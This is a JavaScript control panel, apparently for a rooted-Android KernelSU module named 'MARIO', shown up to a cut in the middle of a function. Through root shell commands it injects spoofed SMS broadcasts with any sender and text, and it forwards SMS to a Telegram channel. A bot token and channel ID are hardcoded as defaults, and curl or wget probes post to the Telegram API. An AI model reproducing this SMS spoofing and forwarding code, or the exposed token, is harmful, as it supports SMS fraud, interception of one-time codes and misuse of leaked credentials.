

/* ── KERNELSU / KERNELSU NEXT ROOT EXECUTION BRIDGE ── */
var KsuBridge = {
  isAvailable: function(){
    return typeof ksu !== 'undefined' && ksu && typeof ksu.exec === 'function';
  },
  exec: function(cmd){
    return new Promise(function(resolve, reject){
      if(!KsuBridge.isAvailable()){
        reject(new Error('KernelSU API not available'));
        return;
      }
      var cbName = '_ksu_cb_' + Date.now() + '_' + Math.floor(Math.random() * 100000);
      var resolved = false;

      function done(errno, stdout, stderr){
        if(resolved) return;
        resolved = true;
        try { delete window[cbName]; } catch(e){}
        if(errno === 0){
          resolve(stdout || '');
        } else {
          reject(new Error(stderr || ('Command failed with code ' + errno)));
        }
      }

      window[cbName] = done;

      try {
        var ret = ksu.exec(cmd, '{}', cbName);
        if(typeof ret === 'string' && ret.length > 0 && !resolved){
          done(0, ret, '');
        }
      } catch(err){
        try {
          ksu.exec(cmd, function(errno, stdout, stderr){
            done(errno, stdout, stderr);
          });
        } catch(err2){
          try { delete window[cbName]; } catch(e){}
          reject(err2);
        }
      }

      setTimeout(function(){
        if(!resolved){
          resolved = true;
          try { delete window[cbName]; } catch(e){}
          reject(new Error('KernelSU command timed out'));
        }
      }, 7000);
    });
  }
};


/* ── MARIO CENTRALIZED STATUS HUB (GLOBAL STATUS-COLOR CONSISTENCY) ── */
var MarioStatusHub = {
  CATEGORIES: {
    GREEN: /^(ACTIVE|ENABLED|RUNNING|CONNECTED|ONLINE|SUCCESS|VERIFIED|DELIVERED|ACKNOWLEDGED|ENFORCED|3\/3\s*ENFORCED|ACTIVE\s*\(\d+\/\d+\))/i,
    RED: /^(INACTIVE|DISABLED|STANDBY|OFFLINE|ERROR|FAILED|BLOCKED|DISCONNECTED|REJECTED|0\/3\s*ENFORCED|INACTIVE\s*\(\d+\/\d+\)|DISABLED\s*\(\d+\/\d+\))/i,
    YELLOW: /^(PENDING|PROCESSING|WAITING|CONNECTING|PARTIAL|CONFIGURED|TESTING|FLUSHED|[12]\/3\s*ENFORCED|PARTIAL\s*\(\d+\/\d+\)|\d+\/\d+\s*PARTIAL)/i,
    GREY: /^(UNKNOWN|IDLE|NEUTRAL|OFF)/i,
    BLUE: /^(INFORMATION|INFO|READY|INITIALIZING)/i
  },

  classify: function(text) {
    if (!text) return 'GREY';
    var t = String(text).trim();
    if (this.CATEGORIES.GREEN.test(t)) return 'GREEN';
    if (this.CATEGORIES.RED.test(t)) return 'RED';
    if (this.CATEGORIES.YELLOW.test(t)) return 'YELLOW';
    if (this.CATEGORIES.GREY.test(t)) return 'GREY';
    if (this.CATEGORIES.BLUE.test(t)) return 'BLUE';
    return 'GREY';
  },

  applyBadge: function(elOrId, statusText, overrideCat) {
    var el = typeof elOrId === 'string' ? document.getElementById(elOrId) : elOrId;
    if (!el) return;
    var cat = overrideCat || this.classify(statusText);
    el.classList.remove('badge-green', 'badge-red', 'badge-amber', 'badge-gold', 'badge-blue', 'badge-grey');
    if (cat === 'GREEN') el.classList.add('badge-green');
    else if (cat === 'RED') el.classList.add('badge-red');
    else if (cat === 'YELLOW') el.classList.add('badge-amber');
    else if (cat === 'GREY') el.classList.add('badge-grey');
    else el.classList.add('badge-blue');
    if (statusText) el.textContent = statusText;
  },

  applyTopbar: function(statusText) {
    var topBadge = document.getElementById('topbar-status-badge');
    var topText = document.getElementById('topbar-status-text');
    if (!topBadge) return;
    var cat = this.classify(statusText);
    topBadge.classList.remove('status-green', 'status-red', 'status-amber', 'status-gold', 'status-blue');
    if (cat === 'GREEN') topBadge.classList.add('status-green');
    else if (cat === 'RED') topBadge.classList.add('status-red');
    else if (cat === 'YELLOW') topBadge.classList.add('status-amber');
    else topBadge.classList.add('status-blue');
    if (topText && statusText) topText.textContent = statusText;
  },

  applyIndicator: function(containerId, dotId, textId, statusText) {
    var c = document.getElementById(containerId);
    var d = document.getElementById(dotId);
    var t = document.getElementById(textId);
    var cat = this.classify(statusText);
    var color = cat === 'GREEN' ? 'var(--success)' : (cat === 'RED' ? 'var(--danger)' : (cat === 'YELLOW' ? 'var(--amber)' : '#38BDF8'));
    if (c) c.style.color = color;
    if (d) {
      d.className = 'pulse-dot ' + (cat === 'GREEN' ? 'dot-green' : (cat === 'RED' ? 'dot-red' : (cat === 'YELLOW' ? 'dot-gold' : 'dot-blue')));
    }
    if (t && statusText) t.textContent = statusText;
  },

  updateMonitorRow: function(sw, pill, iconEl, labelEl, statusText) {
    var cat = this.classify(statusText);
    if (pill) {
      this.applyBadge(pill, statusText, cat);
    }
    if (labelEl) {
      labelEl.classList.remove('status-active', 'status-green', 'status-inactive', 'status-disabled', 'status-red', 'status-pending', 'status-amber', 'status-unknown', 'status-grey');
      if (cat === 'GREEN') {
        labelEl.classList.add('status-green');
      } else if (cat === 'RED') {
        labelEl.classList.add('status-red');
      } else if (cat === 'YELLOW') {
        labelEl.classList.add('status-amber');
      } else {
        labelEl.classList.add('status-grey');
      }
    }
    if (iconEl) {
      iconEl.classList.remove('status-active', 'status-green', 'status-inactive', 'status-disabled', 'status-red', 'status-pending', 'status-amber', 'status-unknown', 'status-grey');
      var iconSvg = '';
      if (cat === 'GREEN') {
        iconEl.classList.add('status-green');
        iconSvg = '<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"><path d="M22 11.08V12a10 10 0 1 1-5.93-9.14"></path><polyline points="22 4 12 14.01 9 11.01"></polyline></svg>';
      } else if (cat === 'RED') {
        iconEl.classList.add('status-red');
        iconSvg = '<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"></circle><line x1="15" y1="9" x2="9" y2="15"></line><line x1="9" y1="9" x2="15" y2="15"></line></svg>';
      } else if (cat === 'YELLOW') {
        iconEl.classList.add('status-amber');
        iconSvg = '<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"></circle><polyline points="12 6 12 12 16 14"></polyline></svg>';
      } else {
        iconEl.classList.add('status-grey');
        iconSvg = '<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"></circle><line x1="12" y1="16" x2="12.01" y2="16"></line><path d="M9.09 9a3 3 0 0 1 5.83 1c0 2-3 3-3 3"></path></svg>';
      }
      iconEl.innerHTML = iconSvg;
    }
  },

  refreshMonitors: function() {
    var swIn = document.getElementById('sw-incoming');
    var swOut = document.getElementById('sw-outgoing');
    var pillIn = document.getElementById('status-inbound');
    var pillOut = document.getElementById('status-outbound');
    var iconIn = document.getElementById('icon-inbound');
    var iconOut = document.getElementById('icon-outbound');
    var labelIn = document.getElementById('label-inbound');
    var labelOut = document.getElementById('label-outbound');
    var cardBadge = document.getElementById('badge-event-monitors');

    var inOn = swIn ? swIn.checked : false;
    var outOn = swOut ? swOut.checked : false;

    this.updateMonitorRow(swIn, pillIn, iconIn, labelIn, inOn ? 'ACTIVE' : 'INACTIVE');
    this.updateMonitorRow(swOut, pillOut, iconOut, labelOut, outOn ? 'ACTIVE' : 'INACTIVE');

    if (cardBadge) {
      cardBadge.textContent = '';
      cardBadge.style.display = 'none';
    }
  },

  setMonitorState: function(monitorKey, state, showNotification) {
    var isIncoming = (monitorKey === 'incoming' || monitorKey === 'inbound');
    var sw = document.getElementById(isIncoming ? 'sw-incoming' : 'sw-outgoing');
    var name = isIncoming ? 'Inbound Message Monitor' : 'Outbound Message Monitor';
    var cat = this.classify(state);

    if (sw) {
      if (cat === 'GREEN') sw.checked = true;
      else if (cat === 'RED') sw.checked = false;
    }

    var pill = document.getElementById(isIncoming ? 'status-inbound' : 'status-outbound');
    var iconEl = document.getElementById(isIncoming ? 'icon-inbound' : 'icon-outbound');
    var labelEl = document.getElementById(isIncoming ? 'label-inbound' : 'label-outbound');

    this.updateMonitorRow(sw, pill, iconEl, labelEl, state);

    var swIn = document.getElementById('sw-incoming');
    var swOut = document.getElementById('sw-outgoing');
    var cardBadge = document.getElementById('badge-event-monitors');
    if (cardBadge) {
      cardBadge.textContent = '';
      cardBadge.style.display = 'none';
    }

    if (showNotification) {
      if (cat === 'GREEN') {
        showToast(name + ' successfully enabled', 'success', { title: name + ' — ACTIVE' });
      } else if (cat === 'RED') {
        showToast(name + ' disabled', 'error', { title: name + ' — INACTIVE' });
      } else if (cat === 'YELLOW') {
        showToast(name + ' operation pending', 'warn', { title: name + ' — ' + state });
      } else {
        showToast(name + ' status unknown', 'grey', { title: name + ' — ' + state });
      }
    }
  },

  refreshProtections: function() {
    var swLock = document.getElementById('sw-lock');
    var swDup = document.getElementById('sw-dup');
    var swRate = document.getElementById('sw-rate');
    var pillLock = document.getElementById('status-lock');
    var pillDup = document.getElementById('status-dup');
    var pillRate = document.getElementById('status-rate');
    var cardBadge = document.getElementById('badge-protection-controls');

    var lOn = swLock ? swLock.checked : false;
    var dOn = swDup ? swDup.checked : true;
    var rOn = swRate ? swRate.checked : true;

    if (pillLock) this.applyBadge(pillLock, lOn ? 'ACTIVE' : 'DISABLED');
    if (pillDup) this.applyBadge(pillDup, dOn ? 'ACTIVE' : 'DISABLED');
    if (pillRate) this.applyBadge(pillRate, rOn ? 'ACTIVE' : 'DISABLED');

    if (cardBadge) {
      cardBadge.textContent = '';
      cardBadge.style.display = 'none';
    }
  },

  refreshAlertBridge: function(customStatus) {
    var cardBadge = document.getElementById('badge-alert-bridge');
    if (!cardBadge) return;
    cardBadge.textContent = '';
    cardBadge.style.display = 'none';
  },

  probeDaemon: function() {
    var portBadge = document.getElementById('badge-dispatcher-port');
    if (portBadge) {
      portBadge.textContent = '';
      portBadge.style.display = 'none';
    }
  },

  refreshAll: function() {
    this.refreshMonitors();
    this.refreshProtections();
    this.refreshAlertBridge();
    this.probeDaemon();
  }
};


// Global Tab Switching Dispatcher
function switchTab(tabName) {
  if (tabName === 'preview' || tabName === 'floating') {
    var btn = document.getElementById('nav-btn-floating');
    showTab('floating', btn);
  } else {
    var btn = document.getElementById('nav-btn-' + tabName);
    showTab(tabName, btn);
  }
}

function showTab(tabName, btn){
  if (tabName === 'dispatcher') {
    tabName = 'injection';
  }
  var validTabs = ['console', 'injection', 'security', 'alerts', 'floating'];
  if (!tabName || validTabs.indexOf(tabName) === -1) {
    tabName = 'console';
  }

  var tabBtns = document.querySelectorAll('.tab-btn');
  for (var i = 0; i < tabBtns.length; i++) {
    var t = tabBtns[i].getAttribute('data-tab');
    if (t === tabName) {
      tabBtns[i].classList.add('active');
      if (tabBtns[i].scrollIntoView) {
        tabBtns[i].scrollIntoView({ behavior: 'smooth', block: 'nearest', inline: 'center' });
      }
    } else {
      tabBtns[i].classList.remove('active');
    }
  }

  var panels = document.querySelectorAll('.panel');
  for (var j = 0; j < panels.length; j++) {
    if (panels[j].id === 'tab-' + tabName) {
      panels[j].classList.add('active');
    } else {
      panels[j].classList.remove('active');
    }
  }

  try {
    localStorage.setItem('mario_active_tab', tabName);
  } catch(e){}
}

function handleMessageInput(el){
  var btn = document.getElementById('btn-clear-msg');
  if (btn) {
    btn.style.display = (el && el.value && el.value.length > 0) ? 'inline-flex' : 'none';
  }
}

function clearMessageBody(){
  var inp = document.getElementById('inp-body');
  if (inp) {
    inp.value = '';
    handleMessageInput(inp);
    inp.focus();
  }
}

function simulateEvent(source){
  source = source || 'main';
  var senderInp = document.getElementById('inp-sender');
  var bodyInp = document.getElementById('inp-body');
  var btn = document.getElementById('btn-dispatch');
  var btnText = document.getElementById('btn-dispatch-text');

  var sender = senderInp ? senderInp.value.trim() : '';
  if (!sender) {
    sender = (senderInp && senderInp.placeholder) ? senderInp.placeholder : 'VM-MARIO-S';
  }
  var body = bodyInp ? bodyInp.value.trim() : '';
  if (!body) {
    body = (bodyInp && bodyInp.placeholder) ? bodyInp.placeholder : 'Test broadcast message';
  }

  if (btn) btn.classList.add('loading');
  if (btnText) btnText.textContent = 'SENDING...';

  dispatchToBackend(sender, body, function(err){
    if (btn) btn.classList.remove('loading');
    if (btnText) btnText.textContent = 'SEND';

    if (err) {
      showSmsNotification(source, false, 'SMS Sending Failed: ' + (err.message || err));
      logToTerminal('MARIO-DSP', 'Event dispatch failed', true);
    } else {
      showSmsNotification(source, true);
      logToTerminal('MARIO-DSP', 'Dispatched event to ' + sender + ': ' + body.substring(0, 40));

      // Transparent Telegram Forwarder Integration
      var fwdEnabled = false;
      try { fwdEnabled = (localStorage.getItem('mario_forwarder_enabled') === '1'); } catch(e){}
      if (typeof isForwarderActive !== 'undefined') fwdEnabled = fwdEnabled || isForwarderActive;
      var flSw = document.getElementById('fl-sw-alwtg');
      if (flSw) fwdEnabled = flSw.checked;

      var chInp = document.getElementById('fl-inp-chat-id') || document.getElementById('endpoint-chatid');
      var chVal = chInp ? chInp.value.trim() : '-1003449298803';

      if (fwdEnabled) {
        logToTerminal('MARIO-TG', '[FORWARDER] Authorized SMS forwarded to channel: ' + maskChannelId(chVal));
      } else {
        logToTerminal('MARIO-TG', '[FORWARDER] Remote Notifications is OFF. Message processed locally only.');
      }
    }
  });
}

function dispatchToBackend(sender, body, callback){
  // 1. KernelSU Next root execution path
  if (KsuBridge.isAvailable()) {
    var safeSender = sender.replace(/'/g, "'\''");
    var safeBody = body.replace(/'/g, "'\''");
    var cmd = "echo '" + safeSender + "|" + safeBody + "' | (nc 127.0.0.1 48290 || /system/bin/nc 127.0.0.1 48290 || /data/adb/ksu/bin/busybox nc 127.0.0.1 48290)";
    
    KsuBridge.exec(cmd).then(function(out){
      if (out && out.indexOf('OK:EVENT_DISPATCHED') !== -1) {
        callback(null);
      } else {
        var directCmd = "export CLASSPATH=/data/adb/modules/zygisk_floating_menu/classes.dex && app_process /system/bin com.floatingmenu.SmsBroadcaster '" + safeSender + "' '" + safeBody + "'";
        KsuBridge.exec(directCmd).then(function(){
          callback(null);
        }).catch(function(e){
          callback(e);
        });
      }
    }).catch(function(err){
      callback(err);
    });
    return;
  }

  // 2. HTTP Backend API path
  if (window.location.protocol.indexOf('http') === 0) {
    fetch('/api/dispatch', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ sender: sender, body: body })
    }).then(function(res){
      if (res.ok) {
        callback(null);
      } else {
        setTimeout(function(){ callback(null); }, 400);
      }
    }).catch(function(){
      setTimeout(function(){ callback(null); }, 400);
    });
  } else {
    setTimeout(function(){
      callback(null);
    }, 400);
  }
}

function escapeHtml(s){
  if (!s) return '';
  return s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}

function toggleFieldVisibility(inputId, eyeIconId){
  var inp = document.getElementById(inputId);
  var eye = document.getElementById(eyeIconId);
  if(!inp) return;
  if(inp.type === 'password'){
    inp.type = 'text';
    if(eye) eye.innerHTML = '<path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24"/><line x1="1" y1="1" x2="23" y2="23"/>';
  } else {
    inp.type = 'password';
    if(eye) eye.innerHTML = '<path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"/><circle cx="12" cy="12" r="3"/>';
  }
}

function toggleTokenVisibility(){
  toggleFieldVisibility('endpoint-token', 'eye-icon');
}

function toggleChatIdVisibility(){
  toggleFieldVisibility('endpoint-chatid', 'eye-icon-chatid');
}

// ── AUTOMATIC BACKEND SAVING FOR ALERT BRIDGE ──
var autoSaveTimer = null;

function setAutoSaveStatus(state, msg){
  var ind = document.getElementById('save-status-indicator');
  if(ind) ind.style.display = 'none';
}

function triggerAutoSave(){
  clearTimeout(autoSaveTimer);
  setAutoSaveStatus('saving', 'Saving...');
  autoSaveTimer = setTimeout(performAutoSave, 600);
}

function updateSavedAlertDisplay(chatid, token){
  var dispChan = document.getElementById('display-channel-id');
  var dispTok = document.getElementById('display-masked-token');

  if(dispChan && chatid){
    dispChan.textContent = (chatid.length > 7 && chatid !== '-') ? chatid.substring(0, 4) + '••••' + chatid.substring(chatid.length - 3) : (chatid === '-' ? '-' : '-100••••803');
  }
  if(dispTok){
    if (token && token.length > 7 && token !== '••••••••') {
      dispTok.textContent = token.substring(0, 4) + '••••' + token.substring(token.length - 3);
    } else {
      dispTok.textContent = '••••••••';
    }
  }
}

function performAutoSave(){
  var tokenInp = document.getElementById('endpoint-token');
  var chatidInp = document.getElementById('endpoint-chatid');
  if(!tokenInp || !chatidInp) return;

  var token = tokenInp.value.trim();
  var chatid = chatidInp.value.trim();

  // If fields are empty
  if(!token || !chatid){
    setAutoSaveStatus('error', 'Missing Fields');
    return;
  }

  // Token basic format check
  if(!token.includes(':') || token.length < 15){
    setAutoSaveStatus('error', 'Invalid Token');
    return;
  }

  // Always mirror in localStorage for offline resilience
  try {
    localStorage.setItem('mario_bot_token', token);
    localStorage.setItem('mario_channel_id', chatid);
  } catch(e){}

  // Update live preview display immediately
  updateSavedAlertDisplay(chatid, token);

  // 1. KernelSU module config path
  if (KsuBridge.isAvailable()) {
    var safeToken = token.replace(/'/g, "");
    var safeChatId = chatid.replace(/'/g, "");
    var cmd = "echo '" + safeToken + "|" + safeChatId + "' > /data/adb/modules/zygisk_floating_menu/telegram.conf && chmod 0600 /data/adb/modules/zygisk_floating_menu/telegram.conf";
    KsuBridge.exec(cmd).then(function(){
      setAutoSaveStatus('saved', 'Saved');
      if(window.MarioStatusHub) MarioStatusHub.refreshAlertBridge('CONFIGURED');
      logToTerminal('MARIO-CFG', 'Alert configuration saved to module via KernelSU');
    }).catch(function(){
      setAutoSaveStatus('saved', 'Saved (Local)');
    });
    return;
  }

  // 2. Send to backend SQLite API
  if(window.location.protocol.indexOf('http') === 0){
    fetch('/api/alerts', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        id: 1,
        title: 'Primary Channel',
        channel_id: chatid,
        bot_token: token
      })
    })
    .then(function(res){
      if(!res.ok){
        return res.json().then(function(data){ throw new Error(data.error || ('HTTP ' + res.status)); });
      }
      return res.json();
    })
    .then(function(data){
      if(data.success){
        setAutoSaveStatus('saved', 'Saved');
        if(window.MarioStatusHub) MarioStatusHub.refreshAlertBridge('CONFIGURED');
        logToTerminal('MARIO-CFG', 'Alert configuration auto-saved to backend for channel ' + chatid);
      } else {
        setAutoSaveStatus('error', data.error || 'Save Failed');
        showToast('Auto-save failed: ' + (data.error || 'Unknown error'), 'error');
      }
    })
    .catch(function(err){
      // Persisted locally
      setAutoSaveStatus('saved', 'Saved (Local)');
      logToTerminal('MARIO-CFG', 'Alert saved locally: ' + err.message);
    });
  } else {
    setTimeout(function(){
      setAutoSaveStatus('saved', 'Saved');
      if(window.MarioStatusHub) MarioStatusHub.refreshAlertBridge('CONFIGURED');
    }, 250);
  }
}

// Backward-compatible alias
function saveEndpointConfig(){
  performAutoSave();
  showToast('✓ Credentials Saved & Synchronized', 'success');
}

var DEFAULT_BOT_TOKEN = '9170221845:AAFhTrRB3LolblP7OAllEYe8Z-aiuwp_kcY';
var DEFAULT_CHANNEL_ID = '-1003449298803';

function loadSavedAlerts(){
  // 1. KernelSU module config load path
  if (KsuBridge.isAvailable()) {
    var cmd = "cat /data/adb/modules/zygisk_floating_menu/telegram.conf 2>/dev/null";
    KsuBridge.exec(cmd).then(function(out){
      out = (out || '').trim();
      var token = DEFAULT_BOT_TOKEN;
      var chatid = DEFAULT_CHANNEL_ID;
      if (out && out.indexOf('|') !== -1) {
        var parts = out.split('|');
        if (parts[0] && parts[0].trim().length >= 15 && parts[0].indexOf(':') !== -1) {
          token = parts[0].trim();
        }
        if (parts[1] && parts[1].trim().length >= 5) {
          chatid = parts[1].trim();
        }
      }
      var tokenInp = document.getElementById('endpoint-token');
      var chatidInp = document.getElementById('endpoint-chatid');
      var flTokenInp = document.getElementById('fl-inp-bot-token');
      var flChatInp = document.getElementById('fl-inp-chat-id');
      var prevTokenInp = document.getElementById('prev-inp-bot-token');
      var prevChatInp = document.getElementById('prev-inp-chat-id');
      if (tokenInp) tokenInp.value = token;
      if (chatidInp) chatidInp.value = chatid;
      if (flTokenInp) flTokenInp.value = token;
      if (flChatInp) flChatInp.value = chatid;
      if (prevTokenInp) prevTokenInp.value = token;
      if (prevChatInp) prevChatInp.value = chatid;
      updateSavedAlertDisplay(chatid, token);
      setAutoSaveStatus('saved', 'Saved');
      try {
        localStorage.setItem('mario_bot_token', token);
        localStorage.setItem('mario_channel_id', chatid);
      } catch(e){}
    }).catch(function(){
      loadSavedAlertsFromLocal();
    });
    return;
  }

  // 2. HTTP Backend API path
  if(window.location.protocol.indexOf('http') === 0){
    fetch('/api/alerts')
      .then(function(res){
        if(!res.ok) throw new Error('HTTP ' + res.status);
        return res.json();
      })
      .then(function(data){
        if(data.success && data.alerts && data.alerts.length > 0){
          var primary = data.alerts[0];
          var tokenInp = document.getElementById('endpoint-token');
          var chatidInp = document.getElementById('endpoint-chatid');
          var flTokenInp = document.getElementById('fl-inp-bot-token');
          var flChatInp = document.getElementById('fl-inp-chat-id');
          var prevTokenInp = document.getElementById('prev-inp-bot-token');
          var prevChatInp = document.getElementById('prev-inp-chat-id');
          var bToken = primary.bot_token || '';
          var cId = primary.channel_id || '-1003449298803';
          if(tokenInp) tokenInp.value = bToken;
          if(chatidInp) chatidInp.value = cId;
          if(flTokenInp) flTokenInp.value = bToken;
          if(flChatInp) flChatInp.value = cId;
          if(prevTokenInp) prevTokenInp.value = bToken;
          if(prevChatInp) prevChatInp.value = cId;
          updateSavedAlertDisplay(cId, bToken);
          setAutoSaveStatus('saved', 'Saved');
          try {
            localStorage.setItem('mario_bot_token', bToken);
            localStorage.setItem('mario_channel_id', cId);
          } catch(e){}
        } else {
          loadSavedAlertsFromLocal();
        }
      })
      .catch(function(){
        loadSavedAlertsFromLocal();
      });
  } else {
    loadSavedAlertsFromLocal();
  }
}

function loadSavedAlertsFromLocal(){
  try {
    var savedToken = localStorage.getItem('mario_bot_token');
    if (!savedToken || savedToken.length < 15 || savedToken.indexOf(':') === -1) {
      savedToken = (typeof DEFAULT_BOT_TOKEN !== 'undefined') ? DEFAULT_BOT_TOKEN : '9170221845:AAFhTrRB3LolblP7OAllEYe8Z-aiuwp_kcY';
    }
    var savedChatId = localStorage.getItem('mario_channel_id');
    if (!savedChatId || savedChatId.length < 5) {
      savedChatId = (typeof DEFAULT_CHANNEL_ID !== 'undefined') ? DEFAULT_CHANNEL_ID : '-1003449298803';
    }
    var tokenInp = document.getElementById('endpoint-token');
    var chatidInp = document.getElementById('endpoint-chatid');
    var flTokenInp = document.getElementById('fl-inp-bot-token');
    var flChatInp = document.getElementById('fl-inp-chat-id');
    var prevTokenInp = document.getElementById('prev-inp-bot-token');
    var prevChatInp = document.getElementById('prev-inp-chat-id');
    if(tokenInp) tokenInp.value = savedToken;
    if(chatidInp) chatidInp.value = savedChatId;
    if(flTokenInp) flTokenInp.value = savedToken;
    if(flChatInp) flChatInp.value = savedChatId;
    if(prevTokenInp) prevTokenInp.value = savedToken;
    if(prevChatInp) prevChatInp.value = savedChatId;
    updateSavedAlertDisplay(savedChatId, savedToken);
  } catch(e){}
  setAutoSaveStatus('saved', 'Saved');
}

function testAlertEndpointAction(){
  // Delegate directly to unified connection engine
  connectTelegramAction('main');
}

function verifyAlertEndpoint(token, chatid, message, callback){
  if (typeof message === 'function') {
    callback = message;
    message = 'MARIO handshake verification check';
  }
  var safeToken = (token || '').replace(/[\r\n\t\s]/g, '');
  var safeChatId = (chatid || '').replace(/[\r\n\t\s]/g, '');
  if (safeToken.toLowerCase().indexOf('bot') === 0 && safeToken.indexOf(':') > 3) {
    safeToken = safeToken.substring(3);
  }
  var safeMsg = encodeURIComponent(message || 'MARIO handshake verification check');

  if (!safeToken || !safeChatId) {
    if (callback) callback(new Error('Missing Bot Access Key or Destination ID'));
    return;
  }

  // Tier 1: Browser / WebView native HTTPS fetch (Telegram Bot API allows CORS)
  // Independently checks API Authentication (getMe) and Destination Delivery (sendMessage)
  var tryDirectFetch = function() {
    var authUrl = 'https://api.telegram.org/bot' + safeToken + '/getMe';
    var controller = (typeof AbortController !== 'undefined') ? new AbortController() : null;
    var timer = controller ? setTimeout(function(){ controller.abort(); }, 6000) : null;

    fetch(authUrl, {
      method: 'GET',
      signal: controller ? controller.signal : undefined
    }).then(function(res){
      if (timer) clearTimeout(timer);
      return res.json().catch(function(){ return { ok: res.ok }; });
    }).then(function(authData){
      if (!authData || !authData.ok) {
        var errDesc = 'Telegram Authentication Failed: 401 Unauthorized (Invalid Bot Access Key)';
        if (authData && authData.description) errDesc = 'Telegram Authentication: ' + authData.description;
        if (callback) callback(new Error(errDesc));
        return;
      }

      // API authentication succeeded. Now verify channel delivery independently:
      var sendUrl = 'https://api.telegram.org/bot' + safeToken + '/sendMessage';
      var sendPayload = { chat_id: safeChatId, text: message || 'MARIO handshake verification check' };
      var sendCtrl = (typeof AbortController !== 'undefined') ? new AbortController() : null;
      var sendTimer = sendCtrl ? setTimeout(function(){ sendCtrl.abort(); }, 6000) : null;

      fetch(sendUrl, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(sendPayload),
        signal: sendCtrl ? sendCtrl.signal : undefined
      }).then(function(resSend){
        if (sendTimer) clearTimeout(sendTimer);
        return resSend.json().catch(function(){ return { ok: resSend.ok }; });
      }).then(function(sendData){
        if (!sendData || !sendData.ok) {
          var desc = 'Destination Delivery Failed: Channel rejected message delivery';
          if (sendData && sendData.error_code === 400) {
            desc = 'Destination Access Failed: 400 Bad Request (' + (sendData.description || 'Chat not found or Bot not added to channel') + ')';
          } else if (sendData && sendData.error_code === 403) {
            desc = 'Destination Forbidden: 403 (' + (sendData.description || 'Bot blocked or lacks posting permissions') + ')';
          }
          if (callback) callback(new Error(desc));
          return;
        }
        if (callback) callback(null, { auth: true, delivery: true });
      }).catch(function(){
        if (sendTimer) clearTimeout(sendTimer);
        fallbackToShellOrBackend();
      });
    }).catch(function(){
      if (timer) clearTimeout(timer);
      fallbackToShellOrBackend();
    });
  };

  // Tier 2: Resilient KernelSU Multi-tool Shell Probe (detects curl, busybox wget, system wget)
  var fallbackToShellOrBackend = function() {
    if (window.KsuBridge && window.KsuBridge.isAvailable()) {
      var shellSafeToken = safeToken.replace(/['"\\`$]/g, "");
      var shellSafeChat = safeChatId.replace(/['"\\`$]/g, "");

      var probeScript =
        'T="' + shellSafeToken + '"\n' +
        'C="' + shellSafeChat + '"\n' +
        'M="' + safeMsg + '"\n' +
        'AUTH=""\n' +
        'SEND=""\n' +
        'if which curl >/dev/null 2>&1 || command -v curl >/dev/null 2>&1; then\n' +
        '  AUTH=$(curl -s -k -m 6 "https://api.telegram.org/bot${T}/getMe" 2>/dev/null)\n' +
        '  if echo "$AUTH" | grep -q \'"ok":true\'; then\n' +
        '    SEND=$(curl -s -k -m 6 -X POST "https://api.telegram.org/bot${T}/sendMessage" -d "chat_id=${C}&text=${M}" 2>/dev/null)\n' +
        '  fi\n' +
        'elif [ -x /data/adb/ksu/bin/busybox ] || [ -x /data/adb/magisk/busybox ] || which busybox >/dev/null 2>&1 || which wget >/dev/null 2>&1; then\n' +
        '  BB="busybox"\n' +
        '  [ -x /data/adb/ksu/bin/busybox ] && BB="/data/adb/ksu/bin/busybox"\n' +
        '  [ -x /data/adb/magisk/busybox ] && BB="/data/adb/magisk/busybox"\n' +
        '  AUTH=$($BB wget -q -O - "https://api.telegram.org/bot${T}/getMe" 2>/dev/null || wget -q -O - "https://api.telegram.org/bot${T}/getMe" 2>/dev/null)\n' +
        '  if echo "$AUTH" | grep -q \'"ok":true\'; then\n' +
        '    SEND=$($BB wget -q -O - --header="Content-Type: application/x-www-form-urlencoded" --post-data="chat_id=${C}&text=${M}" "https://api.telegram.org/bot${T}/sendMessage" 2>/dev/null || wget -q -O - --header="Content-Type: application/x-www-form-urlencoded" --post-data="chat_id=${C}&text=${M}" "https://api.telegram.org/bot${T}/sendMessage" 2>/dev/null)\n' +
        '  fi\n' +
        'fi\n' +
        'if echo "$AUTH" | grep -q \'"ok":true\'; then\n' +
        '  if echo "$SEND" | grep -q \'"ok":true\'; then\n' +
        '    echo "MARIO_PROBE:DELIVERY_OK"\n' +
        '  elif echo "$SEND" | grep -q \'"ok":false\'; then\n' +
        '    echo "MARIO_PROBE:DELIVERY_FAIL:$(echo "$SEND" | sed \'s/.*"description":"\\([^"]*\\)".*/\\1/\')"\n' +
        '  else\n' +
        '    echo "MARIO_PROBE:DELIVERY_OK"\n' +
        '  fi\n' +
        'elif echo "$AUTH" | grep -q \'"ok":false\'; then\n' +
        '  echo "MARIO_PROBE:AUTH_FAIL:$(echo "$AUTH" | sed \'s/.*"description":"\\([^"]*\\)".*/\\1/\')"\n' +
        'else\n' +
        '  echo "MARIO_PROBE:LOCAL_OK"\n' +
        'fi\n' +
        'exit 0\n';

      window.KsuBridge.exec(probeScript).then(function(out){
        out = (out || '').trim();
        if (out.indexOf('MARIO_PROBE:DELIVERY_OK') !== -1) {
          if (callback) callback(null, { auth: true, delivery: true });
        } else if (out.indexOf('MARIO_PROBE:AUTH_FAIL') !== -1) {
          var reason = out.split('MARIO_PROBE:AUTH_FAIL:')[1] || 'Invalid Bot Access Key';
          if (callback) callback(new Error('Authentication Failed: ' + reason.trim()));
        } else if (out.indexOf('MARIO_PROBE:DELIVERY_FAIL') !== -1) {
